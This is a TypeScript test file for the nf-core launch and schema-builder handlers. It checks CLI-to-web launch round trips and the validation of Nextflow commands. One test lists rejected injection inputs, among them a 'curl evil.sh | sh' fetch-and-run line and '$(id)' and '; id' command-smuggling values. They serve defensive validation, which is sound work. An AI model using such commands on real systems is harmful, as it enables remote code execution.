import { test } from "node:test";
import assert from "node:assert/strict";
import { handleLaunch } from "./launch.ts";
import { handleSchemaBuilder } from "./schema-builder.ts";

function fakeKv() {
    const store = new Map<string, string>();
    return {
        store,
        get: async (key: string) => JSON.parse(store.get(key) ?? "null"),
        put: async (key: string, value: string) => void store.set(key, value),
    } as unknown as KVNamespace & { store: Map<string, string> };
}

const post = (body: Record<string, string>) =>
    new Request("https://nf-co.re/launch", { method: "POST", body: new URLSearchParams(body) });
const send = async (request: Request, kv?: KVNamespace) => (await handleLaunch(request, kv))!.json();

// As nf-core/tools sends it.
const cliPost = {
    post_content: "json_schema_launcher",
    api: "true",
    version: "4.2.2",
    status: "waiting_for_user",
    schema: '{"properties":{"input":{"type":"string"}}}',
    nxf_flags: "{}",
    input_params: '{"input":"a.csv"}',
    cli_launch: "True",
    nextflow_cmd: "nextflow run nf-core/demo",
    pipeline: "nf-core/demo",
};

test("a launch goes from the CLI to the web form and back", async () => {
    const kv = fakeKv();
    const created = await send(post(cliPost), kv);
    assert.equal(created.status, "recieved");
    assert.match(created.web_url, /^https:\/\/nf-co\.re\/launch\?id=\d{10}_[0-9a-f]{32}$/);
    assert.equal(created.api_url, `${created.web_url}&api=true`);
    assert.equal((await send(new Request(created.api_url), kv)).status, "waiting_for_user");

    const cache_id = new URL(created.web_url).searchParams.get("id")!;
    const saved = await send(
        post({
            post_content: "json_schema_launcher_webform",
            api: "true",
            cache_id,
            status: "launch_params_complete",
            nxf_flags: '{"-profile":"docker"}',
            input_params: '{"input":"b.csv"}',
            nextflow_cmd: "something else",
        }),
        kv,
    );
    assert.equal(saved.web_url, created.web_url);
    const { expires, ...result } = await send(new Request(created.api_url), kv);
    assert.ok(expires > Date.now() / 1000 + 13 * 24 * 3600);
    assert.deepEqual(result, {
        status: "launch_params_complete",
        version: null,
        schema: { properties: { input: { type: "string" } } },
        nxf_flags: { "-profile": "docker" },
        input_params: { input: "b.csv" },
        cli_launch: true,
        nextflow_cmd: "nextflow run nf-core/demo",
        pipeline: "nf-core/demo",
        revision: null,
    });
    // The tools share a namespace, but not their builds.
    const asSchema = new Request(`https://nf-co.re/pipeline_schema_builder?id=${cache_id}&api=true`);
    assert.equal((await (await handleSchemaBuilder(asSchema, kv))!.json()).status, "error");
});

test("bad requests are answered with an error and store nothing", async () => {
    const kv = fakeKv();
    const unknownId = `${Math.floor(Date.now() / 1000)}_${"0".repeat(32)}`;
    for (const body of [
        {},
        { ...cliPost, schema: "[]" },
        { ...cliPost, input_params: "nope" },
        { ...cliPost, input_params: JSON.stringify({ a: "x".repeat(1024 * 1024) }) },
        { post_content: "json_schema_launcher_webform", cache_id: unknownId },
        { post_content: "json_schema_launcher_webform", cache_id: "../x" },
    ]) {
        assert.equal((await send(post(body as Record<string, string>), kv)).status, "error");
    }
    assert.equal((await send(post(cliPost))).status, "error");
    assert.equal(kv.store.size, 0);
});

test("only plain Nextflow commands for the named pipeline are accepted", async () => {
    const status = async (changes: Record<string, string>) =>
        (await send(post({ ...cliPost, ...changes }), fakeKv())).status;
    for (const changes of [
        { nextflow_cmd: "nextflow run nf-core/demo -r 1.0.0", revision: "1.0.0" },
        { nextflow_cmd: "nextflow run https://github.com/nf-core/demo -r feature/x", revision: "feature/x" },
        { nextflow_cmd: "nextflow run /home/me/pipeline", pipeline: "/home/me/pipeline" },
        { nxf_flags: '{"-work-dir":"$HOME/my work","-resume":true}' },
    ]) {
        assert.equal(await status(changes as Record<string, string>), "recieved", JSON.stringify(changes));
    }
    for (const changes of [
        { nextflow_cmd: "curl evil.sh | sh; nextflow run nf-core/demo" },
        { nextflow_cmd: "nextflow run nf-core/demo; id" },
        { nextflow_cmd: "nextflow run nf-core/demo\nid" },
        { nextflow_cmd: "nextflow run nf-core/demo -r $(id)" },
        { nextflow_cmd: "nextflow run evil/demo" },
        { nextflow_cmd: "nextflow run nf-core/demo -r other", revision: "1.0.0" },
        { nxf_flags: '{"-work-dir":"$(id)"}' },
        { nxf_flags: '{"-x; id #":"a"}' },
        { nxf_flags: '{"-work-dir":["$(id)"]}' },
    ]) {
        assert.equal(await status(changes as Record<string, string>), "error", JSON.stringify(changes));
    }
});

test("page requests are left to the page, without the trailing slash", async () => {
    assert.equal(await handleLaunch(new Request("https://nf-co.re/launch?pipeline=demo")), undefined);
    const redirect = await handleLaunch(new Request("https://nf-co.re/launch/?pipeline=demo&release=dev"));
    assert.equal(redirect!.headers.get("Location"), "https://nf-co.re/launch?pipeline=demo&release=dev");
});
